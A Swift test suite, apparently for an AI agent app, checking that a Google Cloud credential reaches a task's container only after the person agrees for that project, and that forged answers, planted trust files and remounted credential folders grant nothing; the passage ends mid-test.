import Foundation
import SwiftData
import Testing
import ASTRACore
import ASTRAModels
import ASTRAPersistence
import WorkspaceToolSupport
@testable import ASTRA

extension ModelContext {
    /// Says yes, as the person would, for the project at `folder` and a
    /// container made from `image`.
    @MainActor
    @discardableResult
    func trustingContainerCredential(in folder: String, image: String = "astra/test:latest") throws -> ModelContext {
        let identity = ContainerCredentialProject.identity(ofFolder: folder)
        try ContainerCredentialTrustStore(for: self).save(.init(
            subject: .init(
                credentialID: ExecutionEnvironmentCredentialProjection.gcpADCID,
                project: identity.project, projectName: identity.name, source: "image:\(image)"
            ),
            answeredAt: Date(), taskID: nil
        ))
        return self
    }

    /// Says yes for the container `environment` describes, in the checkout at `folder`.
    @MainActor
    @discardableResult
    func trustingContainerCredential(for environment: WorkspaceExecutionEnvironment, in folder: String) throws -> ModelContext {
        try ContainerCredentialTrustStore(for: self).save(.init(
            subject: .resolve(environment: environment, checkout: folder), answeredAt: Date(), taskID: nil
        ))
        return self
    }
}

/// A project decides which programs exist in its container. Before a
/// credential is connected to one, the person is asked, once per project.
@Suite("Container credential trust", .serialized)
@MainActor
struct ContainerCredentialTrustTests {
    private let stop = ContainerCredentialTrustEvent.stopReason
    private let credential = ExecutionEnvironmentCredentialProjection.gcpADCID

    // MARK: - Asked once, and remembered

    @Test("The first launch that would connect the credential stops to ask; Connect is remembered for the project")
    func askedOnceAndRemembered() throws {
        let f = try Fixture(); defer { f.cleanup() }
        let (task, run) = f.task()

        let asked = f.preflight(task, run)
        #expect(!asked.didPass)
        #expect(asked.reason == stop)
        #expect(run.status == .failed)
        #expect(run.stopReason == stop)
        #expect(task.status == .pendingUser)
        #expect(DockerExecutionPlanner.resolveEnvironment(for: task).effectiveCredentialProjections.isEmpty)
        #expect(f.kinds(task) == [.asked])
        let question = try #require(TaskRunStopEvidence.containerCredentialQuestion(events: f.snapshots(task), runID: run.id))
        #expect(question.subject.projectName == (f.root as NSString).lastPathComponent)
        #expect(question.subject.namedImage == "astra/test:latest")
        #expect(question.summary.contains("any program in that container can read it"))
        // What the conversation shows says the same, in full.
        let shown = try #require(f.events(task).first.flatMap { ContainerCredentialTrustEvent.visibleText(payload: $0.payload) })
        #expect(shown.contains(question.summary))

        #expect(ContainerCredentialTrustService.answer(.connect, task: task, modelContext: f.context))
        #expect(f.kinds(task) == [.asked, .connected])
        #expect(TaskRunStopEvidence.containerCredentialQuestion(events: f.snapshots(task), runID: run.id) == nil)
        let retry = f.run(task)
        let passed = f.preflight(task, retry)
        #expect(passed.didPass)
        #expect(passed.auditFields["auto_projected_credentials"] == "true")
        #expect(DockerExecutionPlanner.resolveEnvironment(for: task).effectiveCredentialProjections.map(\.hostPath) == [f.gcloud])
        #expect(try f.containerShell(task).containerCommand(for: "bq ls").errorMessage == nil)
        #expect(f.kinds(task) == [.asked, .connected])

        // Another task of the project launches with no question.
        let (second, secondRun) = f.task()
        #expect(f.preflight(second, secondRun).didPass)
        #expect(f.kinds(second).isEmpty)
        #expect(DockerExecutionPlanner.resolveEnvironment(for: second).effectiveCredentialProjections.map(\.id) == [credential])
    }

    @Test("A run that stopped to ask reads as a question, not as a failure; a refused launch still shows its error")
    func questionIsNotAFailure() throws {
        let f = try Fixture(); defer { f.cleanup() }
        let (task, run) = f.task()
        #expect(f.preflight(task, run).reason == stop)
        run.completedAt = Date()

        let asked = TaskThreadSnapshot(goal: task.goal, createdAt: task.createdAt, events: f.allEvents(task), runs: [run])
        let askedRun = try #require(asked.latestRun)
        // The run recorded an error; the thread shows the question instead.
        let recorded = asked.activity(for: askedRun).notices
        #expect(recorded.contains { $0.type == "error" })
        #expect(!TaskRunNoticePresentationRules.displayed(recorded, for: askedRun).contains { $0.type == "error" })
        #expect(asked.activityPresentation(for: askedRun).issues.isEmpty)
        #expect(!asked.activityPresentation(for: askedRun).prefersExpandedDetails)
        #expect(TaskPresentationState.failedRunLabel(stopReason: run.stopReason) == "Paused for your answer")

        // The last check has no question behind it, so its error is all there is.
        run.stopReason = ContainerCredentialTrustEvent.refusedStopReason
        let refused = TaskThreadSnapshot(goal: task.goal, createdAt: task.createdAt, events: f.allEvents(task), runs: [run])
        let refusedRun = try #require(refused.latestRun)
        #expect(TaskRunNoticePresentationRules.displayed(refused.activity(for: refusedRun).notices, for: refusedRun).contains { $0.type == "error" })
        #expect(TaskPresentationState.failedRunLabel(stopReason: run.stopReason) == "Failed")
    }

    @Test("Yes for one project and image is not yes for another image, or for another project")
    func answerIsForOneProjectAndSource() throws {
        let f = try Fixture(); defer { f.cleanup() }
        try f.context.trustingContainerCredential(in: f.root)

        let (other, otherRun) = f.task(image: "astra/other:latest")
        #expect(f.preflight(other, otherRun).reason == stop)

        let elsewhere = try f.folder("elsewhere")
        let (moved, movedRun) = f.task(root: elsewhere)
        #expect(f.preflight(moved, movedRun, codeDirectory: elsewhere).reason == stop)

        let (same, sameRun) = f.task()
        #expect(f.preflight(same, sameRun).didPass)
    }

    @Test("Commands on the Mac are not asked about")
    func hostIsNotAsked() throws {
        let f = try Fixture(); defer { f.cleanup() }
        let (task, run) = f.task(environment: .host)
        #expect(f.preflight(task, run).didPass)
        #expect(f.kinds(task).isEmpty)
    }

    // MARK: - Not now

    @Test("Not now runs the task with no credential, says so once, tells the agent, and does not ask that task again")
    func notNow() throws {
        let f = try Fixture(); defer { f.cleanup() }
        let (task, run) = f.task()
        #expect(f.preflight(task, run).reason == stop)

        #expect(ContainerCredentialTrustService.answer(.notNow, task: task, modelContext: f.context))
        #expect(f.kinds(task) == [.asked, .notNow])
        #expect(f.store.records().isEmpty)
        for _ in 0..<2 {
            let next = f.run(task)
            #expect(f.preflight(task, next).didPass)
        }
        let environment = DockerExecutionPlanner.resolveEnvironment(for: task)
        #expect(environment.effectiveCredentialProjections.isEmpty)
        #expect(environment.declines(credential, for: task.id))
        #expect(f.kinds(task) == [.asked, .notNow])
        let prompt = try #require(AgentPromptExecutionEnvironmentSection.section(for: task, codeDir: f.root)?.text)
        #expect(prompt.contains("The person chose not to connect their Google credential"))
        #expect(prompt.contains("Google Cloud commands: no Google credential is connected to this container"))
        for command in ["bq ls", "gcloud storage ls"] {
            #expect(try f.containerShell(task).containerCommand(for: command).errorMessage?.contains("host control-plane CLI") == true)
        }

        // A credential that reaches the task's environment some other way is
        // taken out again before anything reads it.
        var carrying = environment
        carrying.setCredentialProjections([.gcpADC(hostPath: f.gcloud)])
        task.executionEnvironmentSnapshotJSON = ExecutionEnvironmentStore.encodeSnapshot(carrying)
        #expect(f.preflight(task, f.run(task)).didPass)
        #expect(DockerExecutionPlanner.resolveEnvironment(for: task).effectiveCredentialProjections.isEmpty)

        // The answer was for this task. A new one asks.
        let (later, laterRun) = f.task()
        #expect(f.preflight(later, laterRun).reason == stop)
    }

    @Test("Not now is not handed to a chained, corrective or forked task, which starts from a copy of the environment")
    func notNowStaysWithItsTask() throws {
        let f = try Fixture(); defer { f.cleanup() }
        let (task, run) = f.task()
        #expect(f.preflight(task, run).reason == stop)
        #expect(ContainerCredentialTrustService.answer(.notNow, task: task, modelContext: f.context))

        ChainedTaskSubmissionService.create(from: task, run: run, modelContext: f.context, goal: "Follow up")
        let chained = try #require(try f.context.fetch(FetchDescriptor<AgentTask>()).first { $0.chainedFromID == task.id })
        let planID = UUID()
        TaskCorrectiveWorkService.recordProposedStep(
            planID: planID, sourceRunID: run.id, failedAssertionID: "tests-pass", failureSummary: "Tests failed",
            suggestedRepair: "Fix the tests", task: task, run: run, modelContext: f.context
        )
        let corrective = try #require(TaskCorrectiveWorkService.createCorrectiveTask(
            from: task, correctiveStepID: TaskCorrectiveWorkQueries.correctiveStepID(planID: planID, failedAssertionID: "tests-pass"),
            modelContext: f.context
        ))
        run.status = .completed
        let forked = try AgentTaskForkService.fork(from: task, upToRun: run, in: f.context)

        for child in [chained, corrective, forked] {
            let copied = DockerExecutionPlanner.resolveEnvironment(for: child)
            #expect(copied.declines(credential, for: task.id) && !copied.declines(credential, for: child.id))
            #expect(TaskExecutionResourceClaimResolver.launchEnvironment(for: child) == copied)
            #expect(AgentPromptExecutionEnvironmentSection.section(for: child, codeDir: f.root)?.text.contains("chose not to connect") == false)
            #expect(f.preflight(child, f.run(child)).reason == stop)
            #expect(f.kinds(child).last == .asked)
        }
        // The task it was said in keeps it.
        #expect(f.preflight(task, f.run(task)).didPass)
        // Each of them can say no for itself, and that is not the source's.
        #expect(ContainerCredentialTrustService.answer(.notNow, task: chained, modelContext: f.context))
        #expect(f.preflight(chained, f.run(chained)).didPass)
        #expect(!DockerExecutionPlanner.resolveEnvironment(for: chained).declines(credential, for: task.id))

        // One that names no task holds wherever it is.
        var environment = f.environment()
        environment.decline(credential, onlyIn: nil)
        let (withheld, withheldRun) = f.task(environment: environment)
        #expect(f.preflight(withheld, withheldRun).didPass)
        environment.decline(credential, onlyIn: task.id)
        #expect(environment.declines(credential, for: chained.id))
        environment.allowAgain(credential)
        #expect(environment == f.environment())

        // What was saved before the answer named its task still counts.
        let saved = #"{"declinedCredentialIDs":["gcp_adc"]}"#
        var fields = try #require(try JSONSerialization.jsonObject(with: JSONEncoder().encode(f.environment())) as? [String: Any])
        fields.merge(try #require(try JSONSerialization.jsonObject(with: Data(saved.utf8)) as? [String: Any])) { _, new in new }
        let older = try JSONDecoder().decode(WorkspaceExecutionEnvironment.self, from: JSONSerialization.data(withJSONObject: fields))
        #expect(older.declines(credential, for: task.id))
    }

    // MARK: - Nothing but the answer grants

    @Test("A saved environment that already carries the credential, as an imported one can, is not an answer")
    func savedProjectionIsNotAnAnswer() throws {
        let f = try Fixture(); defer { f.cleanup() }
        var imported = f.environment()
        imported.setCredentialProjections([.gcpADC(hostPath: f.gcloud)])
        let (task, run) = f.task(environment: imported)
        #expect(ExecutionEnvironmentCredentialReadinessService.evaluate(
            task: task, codeDirectory: f.root, homeDirectoryPath: f.home
        ).state == .ready)

        #expect(f.preflight(task, run).reason == stop)
        #expect(run.status == .failed)
        // Where the container is made, the same plan is refused.
        #expect(ContainerCredentialLaunchGate.refusal(environment: imported, taskID: nil, checkout: f.root, modelContext: f.context) != nil)
        #expect(ContainerCredentialLaunchGate.refusal(environment: imported, taskID: nil, checkout: f.root, modelContext: nil) != nil)
        #expect(ContainerCredentialLaunchGate.refusal(environment: f.environment(), taskID: nil, checkout: f.root, modelContext: f.context) == nil)

        try f.context.trustingContainerCredential(in: f.root)
        #expect(ContainerCredentialLaunchGate.refusal(environment: imported, taskID: nil, checkout: f.root, modelContext: f.context) == nil)
        #expect(f.preflight(task, f.run(task)).didPass)
    }

    @Test("A saved mount of the credential folder under another name is asked about like the credential itself")
    func savedMountOfTheCredentialFolder() throws {
        let f = try Fixture(); defer { f.cleanup() }
        // Nothing in this project asks for Google Cloud.
        let plain = try f.folder("plain", needsGoogle: false)
        var imported = f.environment()
        imported.mounts = [.init(hostPath: (f.gcloud as NSString).deletingLastPathComponent, containerPath: "/x", access: .readOnly, role: .additionalPath)]
        let (task, run) = f.task(root: plain, environment: imported)
        #expect(f.preflight(task, run, codeDirectory: plain).reason == stop)

        // Not now takes the mount out too, so the task is not asked forever.
        #expect(ContainerCredentialTrustService.answer(.notNow, task: task, modelContext: f.context))
        #expect(f.preflight(task, f.run(task), codeDirectory: plain).didPass)
        #expect(DockerExecutionPlanner.resolveEnvironment(for: task).mounts.isEmpty)

        var harmless = f.environment()
        harmless.mounts = [.init(hostPath: plain, containerPath: "/workspace", access: .readWrite, role: .workspace)]
        let (other, otherRun) = f.task(root: plain, environment: harmless)
        #expect(f.preflight(other, otherRun, codeDirectory: plain).didPass)
        #expect(f.kinds(other).isEmpty)
    }

    @Test("A workspace folder that holds the credential is asked about and named, and Not now keeps it out of the container")
    func workspaceFolderThatHoldsTheCredential() throws {
        let f = try Fixture(); defer { f.cleanup() }
        // Nothing in this project asks for Google Cloud, and nothing is saved in its environment.
        let plain = try f.folder("plain", needsGoogle: false)
        let config = (f.gcloud as NSString).deletingLastPathComponent
        func plan(_ task: AgentTask, checkout: String) -> WorkspaceExecutionEnvironment {
            var environment = DockerExecutionPlanner.resolveEnvironment(for: task)
            environment.mounts = DockerExecutionPlanner.mountPlan(
                currentDirectory: checkout, environment: environment, task: task, homeDirectoryPath: f.home
            )
            return environment
        }
        func refusal(_ environment: WorkspaceExecutionEnvironment, checkout: String, task: AgentTask? = nil) -> String? {
            ContainerCredentialLaunchGate.refusal(
                environment: environment, taskID: task?.id, checkout: checkout, modelContext: f.context, homeDirectoryPath: f.home
            )
        }
        for folder in [f.gcloud, config] {
            let (task, run) = f.task(root: plain)
            task.workspace?.additionalPaths = [folder]
            #expect(refusal(plan(task, checkout: plain), checkout: plain) != nil)
            #expect(f.preflight(task, run, codeDirectory: plain).reason == stop)
            let question = try #require(TaskRunStopEvidence.containerCredentialQuestion(events: f.snapshots(task), runID: run.id))
            // A folder that holds more than the credential is named for the rest it shows.
            #expect(question.otherFolders == (folder == config ? ["~/.config"] : []))

            #expect(ContainerCredentialTrustService.answer(.notNow, task: task, modelContext: f.context))
            #expect(f.preflight(task, f.run(task), codeDirectory: plain).didPass)
            let declined = plan(task, checkout: plain)
            #expect(!ContainerCredentialLaunchGate.reachesGoogleCredential(declined, homeDirectoryPath: f.home))
            #expect(declined.mounts.contains { $0.hostPath == plain })
            #expect(refusal(declined, checkout: plain) == nil)
        }

        // The checkout cannot be left out, so the container is not made.
        let (inside, insideRun) = f.task(root: config)
        #expect(f.preflight(inside, insideRun, codeDirectory: config).reason == stop)
        #expect(ContainerCredentialTrustService.answer(.notNow, task: inside, modelContext: f.context))
        #expect(refusal(plan(inside, checkout: config), checkout: config, task: inside)?.contains("holds it") == true)
        // Stopped before the folder is copied for the task: the copy would hold the credential under another name.
        let stoppedRun = f.run(inside)
        #expect(f.preflight(inside, stoppedRun, codeDirectory: config).reason == ContainerCredentialTrustEvent.refusedStopReason)
        #expect(stoppedRun.status == .failed && stoppedRun.stopReason == ContainerCredentialTrustEvent.refusedStopReason)
        #expect(f.allEvents(inside).contains { $0.type == "error" && $0.payload.contains("holds it") })
        let worker = try String(
            contentsOf: URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent()
                .appendingPathComponent("Astra/Services/Runtime/AgentRuntimeWorker.swift"), encoding: .utf8
        )
        let check = try #require(worker.range(of: "preflightCredentialProjectionBeforeLaunch("))
        let copy = try #require(worker.range(of: "IsolationService.prepare("))
        #expect(check.upperBound < copy.lowerBound)
        // Also after another task said yes for the project.
        let (other, otherRun) = f.task(root: config)
        #expect(f.preflight(other, otherRun, codeDirectory: config).reason == stop)
        #expect(ContainerCredentialTrustService.answer(.connect, task: other, modelContext: f.context))
        #expect(refusal(plan(other, checkout: config), checkout: config) == nil)
        #expect(refusal(plan(inside, checkout: config), checkout: config, task: inside)?.contains("holds it") == true)

        // Yes for the project lets the folder in.
        let (task, _) = f.task(root: plain)
        task.workspace?.additionalPaths = [config]
        try f.context.trustingContainerCredential(in: plain)
        #expect(f.preflight(task, f.run(task), codeDirectory: plain).didPass)
        #expect(plan(task, checkout: plain).mounts.contains { $0.hostPath == config })
        #expect(refusal(plan(task, checkout: plain), checkout: plain) == nil)
    }

    @Test("A credential folder attached to one message is asked about, and Not now leaves it out without blocking the run")
    func attachedCredentialFolder() throws {
        let f = try Fixture(); defer { f.cleanup() }
        let plain = try f.folder("plain", needsGoogle: false)
        let (task, run) = f.task(root: plain)
        #expect(f.preflight(task, run, codeDirectory: plain).didPass)
        #expect(f.preflight(task, f.run(task), codeDirectory: plain, inputPaths: [f.gcloud]).reason == stop)

        #expect(ContainerCredentialTrustService.answer(.notNow, task: task, modelContext: f.context))
        #expect(f.preflight(task, f.run(task), codeDirectory: plain, inputPaths: [f.gcloud]).didPass)
        var launched = DockerExecutionPlanner.resolveEnvironment(for: task)
        launched.mounts = DockerExecutionPlanner.mountPlan(
            currentDirectory: plain, environment: launched, task: task,
            additionalReadOnlyInputPaths: [f.gcloud], homeDirectoryPath: f.home
        )
        #expect(!ContainerCredentialLaunchGate.reachesGoogleCredential(launched, homeDirectoryPath: f.home))
        // The container is not asked to protect what it does not get.
        let note = (f.base as NSString).appendingPathComponent("note.txt")
        try "note".write(toFile: note, atomically: true, encoding: .utf8)
        let boundary = ReadOnlyInputEnforcementBoundary(paths: [f.gcloud, note], executionEnvironment: launched)
        let missing = boundary.unprotectedContainerPaths(in: launched.mounts)
        #expect(missing.count == 2)
        func required(_ environment: WorkspaceExecutionEnvironment) -> [String] {
            ContainerCredentialLaunchGate.requiredInputs(missing, in: environment, taskID: task.id, homeDirectoryPath: f.home)
        }
        #expect(required(launched) == missing.filter { $0.hasSuffix("note.txt") })
        // One that a mount still shows stays required, and so does every input of a task that declined nothing.
        var shown = launched
        shown.mounts.append(.init(hostPath: f.home, containerPath: "/home-folder", access: .readWrite, role: .additionalPath))
        #expect(required(shown) == missing)
        var undeclined = launched
        undeclined.allowAgain(credential)
        #expect(required(undeclined) == missing)
    }

    @Test("A launch made before Not now also learns which folders it was about")
    func folderDeclinedAfterTheLaunchWasMade() throws {
        let f = try Fixture(); defer { f.cleanup() }
        let plain = try f.folder("plain", needsGoogle: false)
        let elsewhere = (f.base as NSString).appendingPathComponent("backup")
        let gcloud = (elsewhere as NSString).appendingPathComponent(".config/gcloud")
        try FileManager.default.createDirectory(atPath: gcloud, withIntermediateDirectories: true)
        func environment(connecting folder: String) -> WorkspaceExecutionEnvironment {
            var environment = f.environment()
            environment.setCredentialProjections([.gcpADC(hostPath: folder)])
            environment.mounts = [.init(hostPath: elsewhere, containerPath: "/saved", access: .readOnly, role: .additionalPath)]
            return environment
        }
        let (task, run) = f.task(root: plain, environment: environment(connecting: gcloud))
        #expect(f.preflight(task, run, codeDirectory: plain).reason == stop)
        #expect(ContainerCredentialTrustService.answer(.notNow, task: task, modelContext: f.context))
        // The copy, with and without a no of its own, still names only this Mac user's folder.
        for declined in [false, true] {
            let copy = AgentTask(title: "Copy", goal: "Run", workspace: nil)
            copy.id = task.id
            var saved = environment(connecting: f.gcloud)
            if declined { saved.decline(credential, onlyIn: task.id) }
            copy.executionEnvironmentSnapshotJSON = ExecutionEnvironmentStore.encodeSnapshot(saved)
            ContainerCredentialLaunchGate.keepDeclinedOut(task: task, launchTask: copy, homeDirectoryPath: f.home)
            let launched = DockerExecutionPlanner.resolveEnvironment(for: copy)
            #expect(launched.declines(credential, for: task.id) && launched.effectiveCredentialProjections.isEmpty)
            #expect(launched.declinedCredentialFolders?.contains { $0.hasSuffix("backup/.config/gcloud") } == true)
            #expect(launched.mounts.isEmpty)
        }
    }

    @Test("No container can write where the answers are kept, with or without a credential")
    func answersFolder() throws {
        let f = try Fixture(); defer { f.cleanup() }
        let data = URL(fileURLWithPath: f.base).appendingPathComponent("Data", isDirectory: true)
        let copies = data.appendingPathComponent("WorkspaceCopies/project", isDirectory: true)
        try FileManager.default.createDirectory(at: copies, withIntermediateDirectories: true)
        let container = try ModelContainer(
            for: ASTRASchema.current, migrationPlan: ASTRAMigrationPlan.self,
            configurations: [ModelConfiguration(url: data.appendingPathComponent("app.store"))]
        )
        let answers = ContainerCredentialTrustStore(for: container.mainContext).directory
        func found(_ path: String, _ access: ExecutionEnvironmentMountAccess = .readWrite) -> String? {
            var environment = f.environment()
            environment.mounts = [.init(hostPath: path, containerPath: "/data", access: access, role: .additionalPath)]
            return ContainerCredentialLaunchGate.writableAnswersFolder(in: environment, modelContext: container.mainContext)
        }
        // Before the first answer the folder does not exist yet.
        #expect(!FileManager.default.fileExists(atPath: answers.path))
        #expect(found(data.path) == data.path && found(answers.path) == answers.path)
        try FileManager.default.createDirectory(at: answers.appendingPathComponent("inside"), withIntermediateDirectories: true)
        let link = (f.base as NSString).appendingPathComponent("link")
        try FileManager.default.createSymbolicLink(atPath: link, withDestinationPath: data.path)
        let database = data.appendingPathComponent("app.store").path
        for path in [f.base, f.base + "/DATA", "/System/Volumes/Data", data.path, answers.path, answers.path + "/inside", link, database, database + "-wal", "/"] {
            #expect(found(path) == path, "\(path)")
            #expect(found(path, .readOnly) == nil)
        }
        // The copy a task works in lies beside them and is no way in.
        #expect(found(copies.path) == nil && found(f.root) == nil)
        withExtendedLifetime(container) {}
    }

    @Test("Not now stays with a task that is moved to another container, also once the project has a yes")
    func moveToAnotherContainer() async throws {
        let f = try Fixture(); defer { f.cleanup() }
        let (task, run) = f.task()
        #expect(f.preflight(task, run).reason == stop)
        #expect(ContainerCredentialTrustService.answer(.notNow, task: task, modelContext: f.context))
        // The answer is about the container, and the conversation says no more than that.
        let note = ContainerCredentialTrustEvent(kind: .notNow, subject: .resolve(environment: f.environment(), checkout: f.root)).text
        #expect(note?.hasPrefix("This task's container runs without your Google credential.") == true)
        task.status = .failed
        // The workspace has moved on to another container, with the credential connected, and the project got its yes.
        var newer = f.environment()
        newer.id = "image:newer"
        newer.setCredentialProjections([.gcpADC(hostPath: f.gcloud)])
        let workspace = try #require(task.workspace)
        workspace.activeExecutionEnvironmentJSON = ExecutionEnvironmentStore.encode(newer)
        try f.context.trustingContainerCredential(in: f.root)

        let panel = WorkspaceDockerViewModel(imageInventory: NamedImage(), imagePreparer: NamedImage())
        panel.setWorkspaceForTesting(workspace, selectedTask: task)
        func expectDeclined(_ id: String) {
            let environment = ExecutionEnvironmentStore.decode(task.executionEnvironmentSnapshotJSON)
            #expect(environment.id == id && environment.declines(credential, for: task.id))
            #expect(environment.effectiveCredentialProjections.isEmpty)
        }
        #expect(panel.canSwitchPinnedTaskToWorkspaceEnvironment)
        panel.switchPinnedTaskToWorkspaceEnvironment()
        expectDeclined("image:newer")
        #expect(!panel.canSwitchPinnedTaskToWorkspaceEnvironment)
        #expect(f.preflight(task, f.run(task)).didPass)
        expectDeclined("image:newer")

        // By way of this Mac and back.
        task.status = .failed
        panel.selectHost()
        expectDeclined("host")
        panel.switchPinnedTaskToWorkspaceEnvironment()
        expectDeclined("image:newer")
        // Moved back to Drafts on the board, where this Mac is saved as no environment at all.
        task.status = .draft
        panel.selectHost()
        expectDeclined("host")
        panel.selectCandidate(DockerWorkspaceCandidate(environment: newer, isRunnable: true))
        expectDeclined("image:newer")
        // An image the person names becomes the workspace's too, which has no task's answer.
        #expect(await panel.useImage(named: "python:3.12") == nil)
        expectDeclined("image:python:3.12")
        #expect(!ExecutionEnvironmentStore.decode(workspace.activeExecutionEnvironmentJSON).declines(credential, for: task.id))
        // Another task of the project has its own answer.
        let environment = ExecutionEnvironmentStore.decode(task.executionEnvironmentSnapshotJSON)
        #expect(!environment.declines(credential, for: UUID()))
        #expect(environment.declinedCredentialFolders?.isEmpty == false)
        var others = newer
        others.keepDeclines(of: environment, for: UUID())
        #expect(others == newer)
    }

    @Test("Not now also keeps out a Google credentials folder elsewhere that the environment had connected")
    func credentialFolderElsewhere() throws {
        let f = try Fixture(); defer { f.cleanup() }
        let plain = try f.folder("plain", needsGoogle: false)
        let elsewhere = (f.base as NSString).appendingPathComponent("backup")
        let gcloud = (elsewhere as NSString).appendingPathComponent(".config/gcloud")
        try FileManager.default.createDirectory(atPath: gcloud, withIntermediateDirectories: true)
        var imported = f.environment()
        imported.setCredentialProjections([.gcpADC(hostPath: gcloud)])
        imported.mounts = [.init(hostPath: gcloud, containerPath: "/saved", access: .readOnly, role: .additionalPath)]
        let (task, run) = f.task(root: plain, environment: imported)
        task.workspace?.additionalPaths = [elsewhere]
        #expect(f.preflight(task, run, codeDirectory: plain).reason == stop)
        let question = try #require(TaskRunStopEvidence.containerCredentialQuestion(events: f.snapshots(task), runID: run.id))
        // It is not this Mac user's own, so the person is shown where it is.
        #expect(question.otherFolders.contains { $0.hasSuffix("backup/.config/gcloud") })

        #expect(ContainerCredentialTrustService.answer(.notNow, task: task, modelContext: f.context))
        #expect(f.preflight(task, f.run(task), codeDirectory: plain).didPass)
        func planned(_ task: AgentTask) -> WorkspaceExecutionEnvironment {
            var environment = DockerExecutionPlanner.resolveEnvironment(for: task)
            environment.mounts = DockerExecutionPlanner.mountPlan(
                currentDirectory: plain, environment: environment, task: task, homeDirectoryPath: f.home
            )
            return environment
        }
        let mounts = planned(task).mounts.map(\.hostPath)
        #expect(mounts.contains(plain) && !mounts.contains { $0.contains("/backup") })

        // The last check knows the folder too, should a plan show it.
        var showing = planned(task)
        showing.mounts.append(.init(hostPath: elsewhere, containerPath: "/again", access: .readOnly, role: .additionalPath))
        #expect(ContainerCredentialLaunchGate.refusal(
            environment: showing, taskID: task.id, checkout: plain, modelContext: f.context, homeDirectoryPath: f.home
        ) != nil)
        // A task made from this one is asked again, for the folder as well.
        ChainedTaskSubmissionService.create(from: task, run: run, modelContext: f.context, goal: "Follow up")
        let chained = try #require(try f.context.fetch(FetchDescriptor<AgentTask>()).first { $0.chainedFromID == task.id })
        #expect(f.preflight(chained, f.run(chained), codeDirectory: plain).reason == stop)
    }

    @Test("The agent is told the runner's own decision about setup, also in a copy of the checkout")
    func agentIsToldTheRunnersDecision() throws {
        let h = try HeadlessChatHarness(persistentStore: true); defer { h.cleanup() }
        let project = try ContainerProjectFixture(files: [".devcontainer/devcontainer.json": Self.definition])
        defer { project.remove() }
        let copy = h.workspaceURL.appendingPathComponent("copy").path
        try FileManager.default.createDirectory(atPath: copy, withIntermediateDirectories: true)
        var environment = try #require(
            ContainerDefinitionResolver.definitions(folder: project.path, title: "App").first { $0.isUsable }
        ).environment
        environment.setCredentialProjections([.gcpADC()])
        let task = h.makeTask(runtime: .claudeCode, goal: "Run", model: "test")
        try h.context.save()
        task.executionEnvironmentSnapshotJSON = ExecutionEnvironmentStore.encode(environment)
        let owner = try #require(RuntimeExecutionOwner.acquire(task: task, context: h.context, maxRunSeconds: 60))
        defer { owner.finish() }
        owner.launchCheckout = project.path
        // As the worker does for a task that works in a copy.
        func launch() -> AgentRuntimeRunEnvironmentContext {
            AgentRuntimeRunEnvironmentContext.prepare(
                task: task, currentDirectory: copy, providerLaunchContextText: "", runsProjectCommands: owner.decideContainerProjectCommands
            )
        }
        #expect(launch().appendingContainerGuidance(to: "Run").contains("ASTRA did not run the container setup"))
        #expect(!owner.runsContainerProjectCommands(for: launch().runSnapshot))

        try h.context.trustingContainerCredential(for: environment, in: project.path)
        let trusted = launch()
        #expect(trusted.appendingContainerGuidance(to: "Run").contains("ASTRA runs the project's container setup commands"))
        #expect(owner.runsContainerProjectCommands(for: trusted.runSnapshot))
        // What the agent was told holds until the container is made.
        try project.write(#"{"image": "python:3.12"}"#, to: ".devcontainer/devcontainer.json")
        #expect(owner.runsContainerProjectCommands(for: trusted.runSnapshot))
        #expect(!launch().runsProjectCommands)

        // The prompt built from the task alone says nothing about it.
        let section = try #require(AgentPromptExecutionEnvironmentSection.section(for: task, codeDir: copy)).text
        #expect(!section.contains("ASTRA did not run") && !section.contains("ASTRA runs the project's"))
        // A whole launch asks the real Docker for the image, so the worker's wiring is read here.
        let worker = try String(
            contentsOf: URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent()
                .appendingPathComponent("Astra/Services/Runtime/AgentRuntimeWorker.swift"), encoding: .utf8
        )
        #expect(worker.contains("runsProjectCommands: executionOwner.decideContainerProjectCommands)"))
    }

    @Test("The launch is asked about what it will run, also when its copy of the task is older than the task")
    func launchCopy() throws {
        let f = try Fixture(); defer { f.cleanup() }
        var carrying = f.environment()
        carrying.setCredentialProjections([.gcpADC(hostPath: f.gcloud)])
        let (task, run) = f.task(environment: carrying)
        task.executionEnvironmentSnapshotJSON = ExecutionEnvironmentStore.encodeSnapshot(carrying)
        // A request made now keeps the credential, whatever the task says later.
        let queued = DetachedLaunchProjection(AgentTaskLaunchSnapshot(task: task), from: task)
        defer { withExtendedLifetime(queued) {} }
        task.executionEnvironmentSnapshotJSON = ExecutionEnvironmentStore.encodeSnapshot(f.environment(image: "astra/quiet:latest"))
        try f.context.trustingContainerCredential(in: f.root, image: "astra/quiet:latest")
        #expect(f.preflight(task, run, launchTask: queued.task).reason == stop)

        // After "not now", the older copy loses the credential before anything reads it.
        task.executionEnvironmentSnapshotJSON = ExecutionEnvironmentStore.encodeSnapshot(carrying)
        #expect(ContainerCredentialTrustService.answer(.notNow, task: task, modelContext: f.context))
        #expect(f.preflight(task, f.run(task), launchTask: queued.task).didPass)
        let launched = DockerExecutionPlanner.resolveEnvironment(for: queued.task)
        #expect(launched.effectiveCredentialProjections.isEmpty)
        #expect(launched.declines(credential, for: task.id))
    }

    @Test("Yes is saved only for the question that was shown")
    func answerIsForWhatWasShown() throws {
        let f = try Fixture(); defer { f.cleanup() }
        let (task, run) = f.task()
        #expect(f.preflight(task, run).reason == stop)
        // A card that names another project, as a forged history could show.
        let forged = ContainerCredentialQuestion(subject: .init(
            credentialID: credential, project: "/trusted/.git", projectName: "trusted", source: "build"
        ))
        #expect(ContainerCredentialTrustService.answer(.connect, to: forged, task: task, modelContext: f.context))
        #expect(f.store.records().isEmpty)
        #expect(f.kinds(task) == [.asked])
        // The run that follows asks about what would really be connected.
        let next = f.run(task)
        #expect(f.preflight(task, next).reason == stop)
        let shown = try #require(TaskRunStopEvidence.containerCredentialQuestion(events: f.snapshots(task), runID: next.id))
        #expect(ContainerCredentialTrustService.answer(.connect, to: shown, task: task, modelContext: f.context))
        #expect(f.store.records().count == 1)
    }

    @Test("Files in the project, and a task history that says Connected, grant nothing")
    func projectFilesAndHistoryGrantNothing() throws {
        let f = try Fixture(); defer { f.cleanup() }
        let (task, run) = f.task()
        let subject = ContainerCredentialSubject.resolve(environment: f.environment(), checkout: f.root)
        // The project brings its own copy of an answer, and of ASTRA's export.
        try ContainerCredentialTrustStore(directory: URL(fileURLWithPath: f.root).appendingPathComponent("ContainerCredentialTrust"))
            .save(.init(subject: subject, answeredAt: Date(), taskID: nil))
